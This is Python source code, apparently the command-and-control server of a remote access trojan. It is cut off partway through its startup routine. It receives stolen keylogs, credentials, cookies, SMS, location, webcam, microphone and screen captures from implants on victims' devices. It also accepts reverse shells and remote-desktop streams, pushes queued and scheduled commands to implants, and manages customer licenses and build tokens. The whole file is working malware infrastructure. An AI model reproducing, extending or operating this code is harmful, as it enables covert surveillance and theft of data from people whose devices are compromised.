import asyncio
import json
import re
import time
import uuid
from contextlib import asynccontextmanager
from datetime import datetime
from fastapi import FastAPI

from .sessions import ExfilSession, ShellSession
from .state import (
    TAG_SUBDIRS, get_exfil_dir,
    broadcast_live, close_session, exfil_cmd_writers, exfil_events,
    exfil_pending_cmds,
    shell_sessions, transport_keys, tcp_sign_keys, server_sign_keys,
    _load_transport_keys,
)
from .transport import AesCtrStream, XorReader, XorWriter
from .playbook import check_playbook_triggers
from .audit import log_action
from . import database as _db


EXFIL_FOOTER = b"<<<END>>>\n"

GATE_MAGIC = b"GATE"

# fingerprint → Event; shell handler waits here when ExfilSession hasn't arrived yet
pending_shells: dict[bytes, asyncio.Event] = {}


async def _validate_gate_tcp(reader: asyncio.StreamReader,
                             writer: asyncio.StreamWriter,
                             first4: bytes) -> str | None:
    """Return gate_id (str, may be empty for dev mode) on success, None on rejection."""
    from .state import verify_gate_token_raw, DEV_DIRECT_CONNECT
    if first4 == GATE_MAGIC:
        try:
            tlen_raw = await asyncio.wait_for(reader.readexactly(2), timeout=5)
            tlen = int.from_bytes(tlen_raw, "big")
            if tlen > 256:
                return None
            token = (await asyncio.wait_for(reader.readexactly(tlen), timeout=5)).decode()
            return verify_gate_token_raw(token)
        except Exception:
            return None
    return "" if DEV_DIRECT_CONNECT else None



async def _recv_until(reader, marker: bytes, max_bytes: int = 512) -> bytes:
    buf = b""
    while not buf.endswith(marker):
        b = await reader.readexactly(1)
        buf += b
        if len(buf) > max_bytes:
            raise ValueError(f"header too long: {buf[:64]!r}")
    return buf[:-len(marker)]


async def _flush_exfil_cmds(session_folder: str | None, writer, addr: str) -> None:
    """Send commands that were queued while the implant socket was down.

    The implant reads <<<CMD:...>>> frames from its own exfil connection. A
    command written to a writer that the implant already closed is lost, so
    the routes queue the command and this sends it on the next live frame.
    """
    if not session_folder:
        return
    pend = exfil_pending_cmds.pop(session_folder, None)
    if not pend:
        return
    try:
        for c in pend:
            writer.write(f"<<<CMD:{c}>>>\n".encode())
        await writer.drain()
        print(f"[exfil] {addr}: delivered {len(pend)} queued command(s)")
    except Exception as e:
        exfil_pending_cmds.setdefault(session_folder, []).extend(pend)
        print(f"[exfil] {addr}: queued command delivery failed: {e}")


def _writer_closed(writer) -> bool:
    inner = getattr(writer, "_writer", writer)
    fn = getattr(inner, "is_closing", None)
    return bool(fn and fn())


async def _exfil_cmd_pump(session_folder: str, writer, addr: str) -> None:
    """Send queued commands while the implant connection is open.

    The implant only sends a frame when it has something to report, so a
    command queued on an idle session would wait forever. This pump sends it
    within a couple of seconds and stops when the connection goes away.
    """
    print(f"[exfil] {addr}: command pump started for {session_folder}")
    try:
        while True:
            await asyncio.sleep(2)
            if _writer_closed(writer):
                print(f"[exfil] {addr}: command pump stopped (writer closed)")
                return
            pend = exfil_pending_cmds.pop(session_folder, None)
            if not pend:
                continue
            try:
                for c in pend:
                    writer.write(f"<<<CMD:{c}>>>\n".encode())
                await writer.drain()
                print(f"[exfil] {addr}: sent {len(pend)} queued command(s)")
            except Exception as e:
                exfil_pending_cmds.setdefault(session_folder, []).extend(pend)
                print(f"[exfil] {addr}: command send failed: {e}")
                return
    except asyncio.CancelledError:
        raise
    except Exception:
        return


async def handle_exfil_client(reader: asyncio.StreamReader,
                               writer: asyncio.StreamWriter):
    addr = writer.get_extra_info("peername", ("?", 0))[0]
    session_folder: str | None = None

    xor_stream = None
    try:
        first4 = await asyncio.wait_for(reader.readexactly(4), timeout=10)

        gate_id = None
        if first4 == GATE_MAGIC:
            gate_id = await _validate_gate_tcp(reader, writer, first4)
            if gate_id is None:
                print(f"[exfil] {addr}: invalid gate token, rejecting")
                writer.close()
                return
            print(f"[exfil] {addr}: gate authenticated (gate_id={gate_id!r})")
            first4 = await asyncio.wait_for(reader.readexactly(4), timeout=10)
        else:
            from .state import DEV_DIRECT_CONNECT
            if not DEV_DIRECT_CONNECT:
                # Allow if the 4 bytes are a known transport key fingerprint
                _load_transport_keys()
                if first4 not in transport_keys:
                    print(f"[exfil] {addr}: direct connection rejected (gate required)")
                    writer.close()
                    return

        fingerprint = first4
        key = transport_keys.get(fingerprint)
        if key:
            nonces = await asyncio.wait_for(reader.readexactly(32), timeout=5)
            nonce_client_send = nonces[:16]
            nonce_client_recv = nonces[16:]
            xor_stream = AesCtrStream(key, nonce_client_send, nonce_client_recv)
            reader = XorReader(reader, xor_stream)
            writer = XorWriter(writer, xor_stream)
            print(f"[exfil] {addr}: AES-CTR transport active")

            sign_pem = tcp_sign_keys.get(fingerprint)
            if sign_pem:
                try:
                    challenge = await asyncio.wait_for(reader.readexactly(32), timeout=5)
                    from cryptography.hazmat.primitives import serialization as _ser
                    from cryptography.hazmat.primitives.asymmetric import padding as _apad
                    from cryptography.hazmat.primitives import hashes as _h
                    privkey = _ser.load_pem_private_key(sign_pem.encode(), password=None)
                    sig = privkey.sign(challenge, _apad.PKCS1v15(), _h.SHA256())
                    writer.write(sig)
                    await writer.drain()
                    print(f"[exfil] {addr}: server auth challenge-response OK")
                except Exception as e:
                    print(f"[exfil] {addr}: server auth failed: {e}")
                    try:
                        writer.close()
                    except Exception:
                        pass
                    return
        else:
            print(f"[exfil] {addr}: unknown key fingerprint {fingerprint.hex()}, plaintext mode")
    except (asyncio.TimeoutError, asyncio.IncompleteReadError):
        print(f"[exfil] {addr}: no fingerprint received, plaintext mode")

    exfil_cmd_writers[addr] = writer

    try:
        while True:
            try:
                header = await asyncio.wait_for(
                    _recv_until(reader, b"\n", max_bytes=256), timeout=3600)
            except asyncio.TimeoutError:
                break
            if not header:
                continue

            m = re.match(rb'^<<<([A-Za-z0-9_]+):(\d+)>>>$', header)
            if not m:
                break

            tag    = m.group(1).decode()
            length = int(m.group(2))

            if length > 64 * 1024 * 1024:
                break

            data = await asyncio.wait_for(reader.readexactly(length), timeout=120)
            await reader.readexactly(len(EXFIL_FOOTER))

            # The socket is live now: send anything queued while it was down.
            await _flush_exfil_cmds(session_folder, writer, addr)

            if session_folder:
                sess = shell_sessions.get(session_folder)
                if sess:
                    sess.last_seen = int(time.time())

            if tag.upper() == "IDENT":
                text  = data.decode('utf-8', errors='replace').strip()
                parts = text.split('\n')
                hostname = re.sub(r'[^A-Za-z0-9\-_]', '_', parts[0][:32]) if parts else "unknown"
                username = re.sub(r'[^A-Za-z0-9\-_]', '_', parts[1][:32]) if len(parts) > 1 else "unknown"
                os_type  = parts[2].strip().lower()[:16] if len(parts) > 2 else ""
                if not os_type:
                    os_type = "android" if username == "android" else "desktop"
                session_folder = f"{addr}_{hostname}_{username}"
                (get_exfil_dir() / session_folder).mkdir(parents=True, exist_ok=True)
                print(f"[exfil] session: {session_folder} ({os_type})")
                # Match an earlier ExfilSession (reconnect), never a bare ShellSession:
                # the shell socket has its own reader/writer and must stay attached
                # to the ExfilSession instead of being overwritten by this one.
                existing = None
                if fingerprint:
                    existing = next((s for s in shell_sessions.values()
                                     if isinstance(s, ExfilSession) and
                                     getattr(s, 'fingerprint', None) == fingerprint), None)
                if existing is None:
                    existing = next((s for s in shell_sessions.values()
                                     if isinstance(s, ExfilSession) and s.addr == addr), None)
                if existing is not None:
                    # Update writer so commands go to the new connection
                    existing.writer = writer
                    if xor_stream:
                        existing.xor = xor_stream
                    existing.last_seen = int(time.time())
                    existing.tcp_handler_alive = True
                    # The same address may already be known under an older id
                    # (a session that came in on another transport). Keep this
                    # name as an alias, or the id the UI shows is not found by
                    # the tunnel and command routes.
                    shell_sessions[session_folder] = existing
                    session_folder = existing.id
                if existing is None:
                    fp_hex = fingerprint.hex() if fingerprint else None
                    owner_uid = None
                    if fp_hex:
                        try:
                            owner_uid = await _db.get_user_id_for_transport_key(fp_hex)
                        except Exception:
                            pass
                    esess = ExfilSession(session_folder, addr, writer, user_id=owner_uid, os_type=os_type)
                    if xor_stream:
                        esess.xor = xor_stream
                    esess.fingerprint = fingerprint
                    esess.tcp_handler_alive = True
                    shell_sessions[session_folder] = esess
                    if fingerprint:
                        ev = pending_shells.pop(fingerprint, None)
                        if ev:
                            ev.set()
                    try:
                        await _db.upsert_session(session_folder, owner_uid or "", addr=addr,
                                                 transport_via="exfil", os_type=os_type,
                                                 gate_id=gate_id or None)
                        db_row = await _db.get_session_by_id(session_folder)
                        if db_row:
                            esess.campaign_id = db_row.get("campaign_id")
                    except Exception:
                        pass
                    await broadcast_live({"type": "session_new", "id": session_folder,
                                          "addr": addr, "ts": esess.connected_at,
                                          "via": "exfil", "os": os_type,
                                          "campaign_id": esess.campaign_id})
                    await log_action("implant", "session_connect",
                                     {"session_id": session_folder, "addr": addr,
                                      "via": "exfil", "os": os_type},
                                     session_id=session_folder, ip=addr)
                    asyncio.create_task(check_playbook_triggers(
                        "on_session_new", {"session_id": session_folder, "os": os_type,
                                           "gate_id": gate_id or None,
                                           "via": "exfil"}))
                # A command may have been queued before this connection came up.
                await _flush_exfil_cmds(session_folder, writer, addr)
                asyncio.create_task(_exfil_cmd_pump(session_folder, writer, addr))
                continue

            if tag.upper() == "PARENT":
                parent_sid = data.decode("utf-8", errors="replace").strip()
                if session_folder and parent_sid:
                    sess = shell_sessions.get(session_folder)
                    if sess:
                        sess.parent_session_id = parent_sid
                        try:
                            await _db.update_session_parent(session_folder, parent_sid)
                        except Exception:
                            pass
                        await broadcast_live({"type": "session_parent",
                                              "id": session_folder,
                                              "parent_id": parent_sid})
                continue

            if tag.upper() == "SHELL_OUTPUT":
                if session_folder:
                    sess = shell_sessions.get(session_folder)
                    if sess:
                        if sess.shell_output_queue is None:
                            sess.shell_output_queue = asyncio.Queue()
                        await sess.shell_output_queue.put(data)
                        await broadcast_live({
                            "type": "shell_output",
                            "id": session_folder,
                            "data": data.decode("utf-8", errors="replace"),
                        })
                continue

            if tag.upper() == "MSFX":
                if session_folder:
                    sess = shell_sessions.get(session_folder)
                    if sess and getattr(sess, "msf_tunnel", None):
                        await sess.msf_tunnel.recv_queue.put(data)
                continue

            if tag.upper() == "MSFSTATUS":
                status_str = data.decode("utf-8", errors="replace").strip()
                if session_folder:
                    sess = shell_sessions.get(session_folder)
                    if sess and getattr(sess, "msf_tunnel", None):
                        tun = sess.msf_tunnel
                        if status_str.startswith("error"):
                            tun.status = "error"
                        elif status_str == "stopped":
                            tun.status = "stopped"
                        elif status_str == "running":
                            tun.status = "running"
                    await broadcast_live({
                        "type": "msf_status",
                        "session_id": session_folder,
                        "status": status_str,
                    })
                continue

            if tag.upper() == "SELFDESTRUCT":
                print(f"[exfil] {addr}: self-destruct received, closing session")
                for sid, s in list(shell_sessions.items()):
                    if s.addr == addr:
                        await close_session(sid)
                break

            ts  = datetime.now().strftime("%Y%m%d_%H%M%S")
            pid = str(int(time.time() * 1000) % 100000)

            if session_folder:
                base = get_exfil_dir() / session_folder
            else:
                safe_ip = addr.replace('.', '_').replace(':', '_')
                base = get_exfil_dir() / safe_ip
                base.mkdir(parents=True, exist_ok=True)

            subdir   = TAG_SUBDIRS.get(tag.upper(), "misc")
            save_dir = base / subdir
            save_dir.mkdir(parents=True, exist_ok=True)

            orig_path = ""

            if tag.upper() == "FILE":
                nl = data.find(b'\n')
                if nl > 0:
                    orig_path = data[:nl].decode('utf-8', errors='replace').strip()
                    data = data[nl + 1:]
                    basename = orig_path.replace('\\', '/').split('/')[-1]
                    safe = re.sub(r'[^A-Za-z0-9._\-]', '_', basename)[:80] or 'file'
                    name = f"file_{ts}_{pid}_{safe}"
                else:
                    name = f"file_{ts}_{pid}.bin"
            elif tag.upper() == "WEBCAM":
                ext  = ".jpg" if (len(data) > 1 and data[0] == 0xFF and data[1] == 0xD8) else ".bmp"
                name = f"webcam_{ts}_{pid}{ext}"
            elif tag.upper() == "SCREENSHOT":
                ext  = ".jpg" if (len(data) > 1 and data[0] == 0xFF and data[1] == 0xD8) else ".bmp"
                name = f"screenshot_{ts}_{pid}{ext}"
            elif tag.upper() == "CAMERA":
                ext  = ".jpg" if (len(data) > 1 and data[0] == 0xFF and data[1] == 0xD8) else ".bin"
                name = f"camera_{ts}_{pid}{ext}"
            elif tag.upper() == "MICROPHONE":
                name = f"microphone_{ts}_{pid}.m4a"
            else:
                ext_map = {
                    "KEYLOG":        ".txt",
                    "CLIPBOARD":     ".txt",
                    "CLIPBOARD_IMG": ".bmp",
                    "RECON":         ".txt",
                    "AUDIO":         ".wav",
                    "CREDS":         ".txt",
                    "COOKIES":       ".txt",
                    "SMS":           ".txt",
                    "LOCATION":      ".txt",
                    "DEBUG":         ".txt",
                }
                ext  = ext_map.get(tag.upper(), ".bin")
                name = f"{tag.lower()}_{ts}_{pid}{ext}"

            path = save_dir / name
            path.write_bytes(data)

            if tag.upper() == "FILE" and orig_path:
                (save_dir / (name + ".meta")).write_text(
                    json.dumps({"orig_path": orig_path}))

            from .media import maybe_compress
            path = maybe_compress(tag, path)

            # Compression reads the plaintext, so this comes after it.
            from .exfil_crypto import encrypt_in_place
            path = encrypt_in_place(path)
            name = path.name

            rel_path = str(path.relative_to(get_exfil_dir())).replace('\\', '/')
            session  = session_folder or path.relative_to(get_exfil_dir()).parts[0]

            event = {
                "type":      "exfil",
                "tag":       tag.upper(),
                "filename":  name,
                "rel_path":  rel_path,
                "session":   session,
                "size":      path.stat().st_size,
                "orig_path": orig_path,
                "ts":        int(time.time()),
            }
            exfil_events.append(event)
            if len(exfil_events) > 50:
                del exfil_events[:-50]

            await broadcast_live(event)

    except (asyncio.TimeoutError, asyncio.IncompleteReadError, ConnectionResetError) as e:
        print(f"[exfil] {addr}: link closed ({type(e).__name__})")
    except Exception as e:
        print(f"[exfil] error from {addr}: {e}")
    finally:
        exfil_cmd_writers.pop(addr, None)
        dead = [sid for sid, s in shell_sessions.items()
                if getattr(s, 'via', None) == 'exfil' and s.addr == addr]
        for sid in dead:
            s = shell_sessions.get(sid)
            if s:
                s.tcp_handler_alive = False
            shell_sessions.pop(sid, None)
            try:
                await _db.mark_session_disconnected(sid)
            except Exception:
                pass
            await broadcast_live({"type": "session_closed", "id": sid})
            await log_action("implant", "session_disconnect",
                             {"session_id": sid, "addr": addr, "via": "exfil"},
                             session_id=sid, ip=addr)
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass


async def start_receiver(port: int):
    try:
        server = await asyncio.start_server(handle_exfil_client, "0.0.0.0", port)
    except OSError as e:
        print(f"[!] Exfil receiver could not bind :{port}: {e}")
        return
    print(f"[+] Exfil receiver listening on :{port}")
    async with server:
        await server.serve_forever()


async def handle_shell_client(reader: asyncio.StreamReader,
                               writer: asyncio.StreamWriter):
    addr = writer.get_extra_info("peername", ("?", 0))[0]

    shell_xor = None
    fingerprint = None
    try:
        first4 = await asyncio.wait_for(reader.readexactly(4), timeout=10)

        gate_id = None
        if first4 == GATE_MAGIC:
            gate_id = await _validate_gate_tcp(reader, writer, first4)
            if gate_id is None:
                print(f"[shell] {addr}: invalid gate token, rejecting")
                writer.close()
                return
            print(f"[shell] {addr}: gate authenticated (gate_id={gate_id!r})")
            first4 = await asyncio.wait_for(reader.readexactly(4), timeout=10)
        else:
            from .state import DEV_DIRECT_CONNECT
            if not DEV_DIRECT_CONNECT:
                _load_transport_keys()
                if first4 not in transport_keys:
                    print(f"[shell] {addr}: direct connection rejected (gate required)")
                    writer.close()
                    return

        fingerprint = first4
        key = transport_keys.get(fingerprint)
        if key:
            nonces = await asyncio.wait_for(reader.readexactly(32), timeout=5)
            shell_xor = AesCtrStream(key, nonces[:16], nonces[16:])
            reader = XorReader(reader, shell_xor)
            writer = XorWriter(writer, shell_xor)
            print(f"[shell] {addr}: AES-CTR transport active")
        else:
            print(f"[shell] {addr}: unknown key fingerprint, plaintext mode")
    except (asyncio.TimeoutError, asyncio.IncompleteReadError):
        print(f"[shell] {addr}: no fingerprint received, plaintext mode")

    def _find_exfil_by_fingerprint():
        return next((s for s in shell_sessions.values()
                     if isinstance(s, ExfilSession) and
                     getattr(s, 'fingerprint', None) == fingerprint), None)

    def _find_exfil_by_addr():
        return next((s for s in shell_sessions.values()
                     if isinstance(s, ExfilSession) and s.addr == addr), None)

    existing = None
    if fingerprint:
        existing = _find_exfil_by_fingerprint()
    if not existing:
        existing = _find_exfil_by_addr()

    # Shell can arrive before the exfil session is registered (race at startup).
    # Wait up to 10 s for the ExfilSession to appear before falling back to standalone.
    if not existing and fingerprint:
        ev = asyncio.Event()
        pending_shells[fingerprint] = ev
        try:
            await asyncio.wait_for(ev.wait(), timeout=10)
            existing = _find_exfil_by_fingerprint()
            if not existing:
                existing = _find_exfil_by_addr()
        except asyncio.TimeoutError:
            pass
        finally:
            pending_shells.pop(fingerprint, None)

    if existing:
        existing.shell_reader = reader
        existing.shell_writer = writer
        existing.shell_done   = asyncio.Event()
        existing.shell_xor    = shell_xor
        print(f"[+] Shell attached to exfil session: {existing.id} ({addr})")
        await broadcast_live({
            "type": "shell_ready",
            "id":   existing.id,
            "addr": addr,
        })
        try:
            await existing.shell_done.wait()
        except asyncio.CancelledError:
            pass
        finally:
            existing.shell_reader = None
            existing.shell_writer = None
            existing.shell_done   = None
            print(f"[-] Shell detached from exfil session: {existing.id} ({addr})")
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass
        return

    sid     = uuid.uuid4().hex[:8]
    fp_hex = fingerprint.hex() if fingerprint else None
    shell_uid = None
    if fp_hex:
        try:
            shell_uid = await _db.get_user_id_for_transport_key(fp_hex)
        except Exception:
            pass
    session = ShellSession(sid, addr, reader, writer, user_id=shell_uid)
    shell_sessions[sid] = session
    print(f"[+] Shell connected: {addr} -> session {sid}")
    try:
        await _db.upsert_session(sid, shell_uid or "", addr=addr, transport_via="shell",
                                     gate_id=gate_id or None)
        db_row = await _db.get_session_by_id(sid)
        if db_row:
            session.campaign_id = db_row.get("campaign_id")
    except Exception:
        pass

    import socket as _socket
    try:
        sock = writer.transport.get_extra_info("socket")
        if sock:
            sock.setsockopt(_socket.SOL_SOCKET, _socket.SO_KEEPALIVE, 1)
            sock.setsockopt(_socket.IPPROTO_TCP, _socket.TCP_KEEPIDLE, 10)
            sock.setsockopt(_socket.IPPROTO_TCP, _socket.TCP_KEEPINTVL, 5)
            sock.setsockopt(_socket.IPPROTO_TCP, _socket.TCP_KEEPCNT, 3)
    except Exception:
        pass

    await broadcast_live({
        "type": "session_new",
        "id":   sid,
        "addr": addr,
        "ts":   session.connected_at,
        "via":  "shell",
        "campaign_id": session.campaign_id,
    })
    await log_action("implant", "session_connect",
                     {"session_id": sid, "addr": addr, "via": "shell"},
                     session_id=sid, ip=addr)
    asyncio.create_task(check_playbook_triggers(
        "on_session_new", {"session_id": sid, "os": "", "gate_id": None, "via": "shell"}))

    async def _tcp_health_monitor():
        try:
            while not session.done.is_set():
                await asyncio.sleep(2)
                if session.done.is_set():
                    return
                transport = writer.transport
                if transport is None or transport.is_closing():
                    session.done.set()
                    return
        except asyncio.CancelledError:
            pass

    monitor = asyncio.create_task(_tcp_health_monitor())
    try:
        await session.done.wait()
    except asyncio.CancelledError:
        pass
    finally:
        monitor.cancel()
        try:
            await monitor
        except asyncio.CancelledError:
            pass
        shell_sessions.pop(sid, None)
        try:
            await _db.mark_session_disconnected(sid)
        except Exception:
            pass
        print(f"[-] Shell disconnected: {addr} (session {sid})")
        await broadcast_live({"type": "session_closed", "id": sid})
        await log_action("implant", "session_disconnect",
                         {"session_id": sid, "addr": addr, "via": "shell"},
                         session_id=sid, ip=addr)
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass


async def start_shell_listener(port: int):
    try:
        server = await asyncio.start_server(handle_shell_client, "0.0.0.0", port)
    except OSError as e:
        print(f"[!] Shell listener could not bind :{port}: {e}")
        return
    print(f"[+] Shell listener listening on :{port}")
    async with server:
        await server.serve_forever()




async def handle_desktop_client(reader: asyncio.StreamReader,
                                writer: asyncio.StreamWriter):
    addr = writer.get_extra_info("peername", ("?", 0))[0]

    desktop_xor = None
    fingerprint = None
    try:
        first4 = await asyncio.wait_for(reader.readexactly(4), timeout=10)

        gate_id = None
        if first4 == GATE_MAGIC:
            gate_id = await _validate_gate_tcp(reader, writer, first4)
            if gate_id is None:
                print(f"[desktop] {addr}: invalid gate token, rejecting")
                writer.close()
                return
            print(f"[desktop] {addr}: gate authenticated (gate_id={gate_id!r})")
            first4 = await asyncio.wait_for(reader.readexactly(4), timeout=10)
        else:
            from .state import DEV_DIRECT_CONNECT
            if not DEV_DIRECT_CONNECT:
                print(f"[desktop] {addr}: direct connection rejected (gate required)")
                writer.close()
                return

        fingerprint = first4
        key = transport_keys.get(fingerprint)
        if key:
            nonces = await asyncio.wait_for(reader.readexactly(32), timeout=5)
            desktop_xor = AesCtrStream(key, nonces[:16], nonces[16:])
            reader = XorReader(reader, desktop_xor)
            writer = XorWriter(writer, desktop_xor)
            print(f"[desktop] {addr}: AES-CTR transport active")
        else:
            print(f"[desktop] {addr}: unknown key fingerprint, plaintext mode")
    except (asyncio.TimeoutError, asyncio.IncompleteReadError):
        print(f"[desktop] {addr}: no fingerprint received")

    try:
        magic = await asyncio.wait_for(reader.readexactly(8), timeout=5)
        if magic != b"GRVKDESK":
            print(f"[desktop] {addr}: bad magic {magic!r}")
            try:
                writer.close()
            except Exception:
                pass
            return
    except (asyncio.TimeoutError, asyncio.IncompleteReadError):
        try:
            writer.close()
        except Exception:
            pass
        return

    existing = None
    if fingerprint:
        existing = next((s for s in shell_sessions.values()
                         if isinstance(s, ExfilSession) and
                         getattr(s, 'fingerprint', None) == fingerprint), None)
    if not existing:
        existing = next((s for s in shell_sessions.values()
                         if isinstance(s, ExfilSession) and s.addr == addr), None)
    if not existing:
        print(f"[desktop] {addr}: no matching session")
        try:
            writer.close()
        except Exception:
            pass
        return

    existing.desktop_reader = reader
    existing.desktop_writer = writer
    existing.desktop_done = asyncio.Event()

    print(f"[+] Desktop stream attached to session: {existing.id} ({addr})")
    await broadcast_live({
        "type": "desktop_ready",
        "id": existing.id,
        "addr": addr,
    })

    try:
        await existing.desktop_done.wait()
    except asyncio.CancelledError:
        pass
    finally:
        existing.desktop_reader = None
        existing.desktop_writer = None
        existing.desktop_done = None
        print(f"[-] Desktop stream detached: {existing.id} ({addr})")
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass


async def start_desktop_listener(port: int):
    try:
        server = await asyncio.start_server(handle_desktop_client, "0.0.0.0", port)
    except OSError as e:
        print(f"[!] Desktop listener could not bind :{port}: {e}")
        return
    print(f"[+] Desktop stream listener on :{port}")
    async with server:
        await server.serve_forever()



STALE_SESSION_TIMEOUT = 120
HTTP_ACTIVE_THRESHOLD = 300  # must match sessions_routes.py

async def _periodic_cleanup():
    from . import database as _db
    from .state import (build_token_to_user, revoke_http_auth_token, close_session,
                        http_sessions_rev, http_pending_cmds, broadcast_live)
    from .scheduler import next_cron_time
    from .playbook import check_playbook_triggers
    while True:
        await asyncio.sleep(60)
        try:
            now = int(time.time())
            stale = [
                sid for sid, sess in list(shell_sessions.items())
                if hasattr(sess, "last_seen")
                and (now - sess.last_seen) > STALE_SESSION_TIMEOUT
                and not getattr(sess, "tcp_handler_alive", False)
            ]
            for sid in stale:
                print(f"[cleanup] Reaping stale session {sid} (no checkin for >{STALE_SESSION_TIMEOUT}s)")
                await close_session(sid)

            # Broadcast session_closed for HTTP sessions that fell out of the active
            # window (not in shell_sessions) so the frontend updates without a refresh
            try:
                db_http_stale = await _db.get_stale_http_sessions(now - HTTP_ACTIVE_THRESHOLD)
                for row in db_http_stale:
                    sid = row["id"]
                    if sid not in shell_sessions:
                        await _db.mark_session_disconnected(sid)
                        await broadcast_live({"type": "session_closed", "id": sid})
            except Exception:
                pass

            await _db.cleanup_expired_refresh_tokens()

            try:
                from pathlib import Path as _Path
                cutoff_ms = (now - 365 * 86400) * 1000
                expired_rel_paths = await _db.chat_purge_expired(cutoff_ms)
                if expired_rel_paths:
                    _attach_dir = _Path(__file__).parent.parent / "data" / "chat_attachments"
                    for rp in expired_rel_paths:
                        try:
                            p = _attach_dir / rp
                            if p.exists():
                                p.unlink()
                            parent = p.parent
                            if parent.exists() and not any(parent.iterdir()):
                                parent.rmdir()
                        except Exception:
                            pass
                    print(f"[cleanup] Purged {len(expired_rel_paths)} expired chat attachment(s)")
            except Exception:
                pass

            expired_tokens = []
            checked_users: dict[str, bool] = {}
            for token, uid in list(build_token_to_user.items()):
                if uid not in checked_users:
                    checked_users[uid] = await _db.is_license_active(uid)
                if not checked_users[uid]:
                    expired_tokens.append(token)

            for token in expired_tokens:
                revoke_http_auth_token(token)
                build_token_to_user.pop(token, None)

            if expired_tokens:
                print(f"[cleanup] Revoked {len(expired_tokens)} build token(s) from expired licenses")

            due = await _db.get_due_scheduled_commands(now)
            for sched in due:
                sid = sched["session_id"]
                session = shell_sessions.get(sid)
                if not session:
                    continue
                cmd = sched["command"]
                arg = sched.get("arg", "")
                cmd_str = f"{cmd}:{arg}" if arg else cmd
                via = getattr(session, "via", "shell")
                try:
                    if via == "http":
                        raw_sid = http_sessions_rev.get(sid)
                        if raw_sid:
                            prev = http_pending_cmds.get(raw_sid, "")
                            http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
                    elif via == "exfil":
                        session.writer.write(f"<<<CMD:{cmd_str}>>>\n".encode())
                        await session.writer.drain()
                    else:
                        session.writer.write(f"\x01C2:{cmd_str}\n".encode())
                        await session.writer.drain()
                    print(f"[scheduler] Executed {cmd} on {sid}")
                except Exception as e:
                    print(f"[scheduler] Failed {cmd} on {sid}: {e}")

                next_run = next_cron_time(sched["schedule_cron"], now)
                if next_run:
                    await _db.update_scheduled_next_run(sched["id"], next_run)
                else:
                    await _db.toggle_scheduled_command(sched["id"], False)

            await check_playbook_triggers("on_schedule", {})

            if now % 21600 < 60:
                from .gate_monitor import check_all_gates
                asyncio.create_task(check_all_gates())

            if now % 86400 < 60:
                from .audit_retention import cleanup_old_audit_entries
                pruned = await cleanup_old_audit_entries()
                if pruned:
                    print(f"[cleanup] Pruned {pruned} old audit entries")
                from .exfil_retention import cleanup_old_exfil, empty_session_dirs
                from .state import get_exfil_dir
                rep = await cleanup_old_exfil()
                if rep.get("rows") or rep.get("files"):
                    print(f"[cleanup] Exfil retention: {rep['rows']} rows, {rep['files']} files")
                if rep.get("enabled"):
                    empty_session_dirs(get_exfil_dir())
                await _db.delete_old_notifications(30)

        except Exception as e:
            print(f"[cleanup] Error: {e}")


async def _periodic_license_expiry_check():
    from . import database as _db
    from .webhooks import notify_license_expiring
    _notified: set[str] = set()
    while True:
        await asyncio.sleep(3600)
        try:
            now = int(time.time())
            dbc = await _db.get_db()
            rows = await dbc.execute_fetchall(
                "SELECT u.id, u.username, l.expires_at FROM users u "
                "JOIN licenses l ON u.license_id = l.id "
                "WHERE l.revoked = 0 AND l.expires_at > ? AND l.expires_at < ?",
                (now, now + 3 * 86400))
            for r in rows:
                days_left = max(1, (r["expires_at"] - now) // 86400)
                key = f"{r['id']}:{days_left}"
                if key not in _notified:
                    _notified.add(key)
                    await notify_license_expiring(r["username"], days_left)
            _notified = {k for k in _notified if int(k.split(":")[-1]) > 0}
        except Exception as e:
            print(f"[license-check] Error: {e}")


@asynccontextmanager
async def lifespan(app: FastAPI):
    from . import database as _db
    from .state import build_token_to_user
    await _db.init_db()
    await _db.seed_admin()
    await _db._migrate_totp_replay_columns()
    print("[+] Database initialized")

    from . import server_config as _sc
    await _sc.get_config()
    print("[+] Server config loaded")

    _load_transport_keys()
    print(f"[+] Loaded {len(transport_keys)} transport key(s) from previous builds")

    token_map = await _db.load_build_token_map()
    build_token_to_user.update(token_map)
    from .state import http_auth_tokens
    for token in token_map:
        http_auth_tokens.add(token)
    print(f"[+] Loaded {len(token_map)} build token→user mapping(s) from database")

    sign_key_map = await _db.load_sign_key_map()
    for tok, pem in sign_key_map.items():
        if tok not in server_sign_keys:
            server_sign_keys[tok] = pem
    print(f"[+] Loaded {len(sign_key_map)} server sign key(s) from database")

    from .state import gate_tokens, gate_token_to_id
    loaded_gate_tokens = await _db.get_all_gate_tokens()
    gate_tokens.update(loaded_gate_tokens)
    gate_token_to_id.update(await _db.get_gate_token_to_id_map())

    from .codegen.constants import get_output_dir as _god
    relay_dir = _god() / "_relays"
    if relay_dir.exists():
        for meta_file in relay_dir.glob("*/gate_meta.json"):
            try:
                meta = json.loads(meta_file.read_text())
                token = meta.get("gate_token", "")
                gate_id_file = meta.get("gate_id", "")
                if token and token not in gate_tokens:
                    gate_tokens.add(token)
                if token and gate_id_file and token not in gate_token_to_id:
                    gate_token_to_id[token] = gate_id_file
            except Exception:
                continue
    print(f"[+] Loaded {len(gate_tokens)} gate token(s) (db={len(loaded_gate_tokens)}, files={len(gate_tokens) - len(loaded_gate_tokens)})")

    from .state import (
        http_sessions, http_sessions_rev, shell_sessions,
        seal_session_keys, get_exfil_dir,
    )
    # Mark orphaned TCP sessions (died when the server process exited) as disconnected
    await _db.disconnect_orphaned_tcp_sessions()

    from .sessions import ExfilSession
    live_rows = await _db.load_live_sessions()
    restored = 0
    stale_dropped = 0
    _now = int(time.time())
    for row in live_rows:
        sid = row["sid"]
        folder = row["folder"]
        addr = row["addr"]
        os_type = row.get("os_type", "")
        user_id = row.get("user_id", "")
        seal_hex = row.get("seal_key_hex", "")
        updated_at = row.get("updated_at", 0)
        if not (get_exfil_dir() / folder).exists():
            await _db.delete_live_session(sid)
            continue
        # Drop sessions that haven't polled within the active window — the
        # implant is gone and restoring them would show a ghost as "online".
        if (_now - updated_at) > HTTP_ACTIVE_THRESHOLD:
            await _db.delete_live_session(sid)
            try:
                await _db.mark_session_disconnected(folder)
            except Exception:
                pass
            stale_dropped += 1
            continue
        http_sessions[sid] = folder
        http_sessions_rev[folder] = sid
        if folder not in shell_sessions:
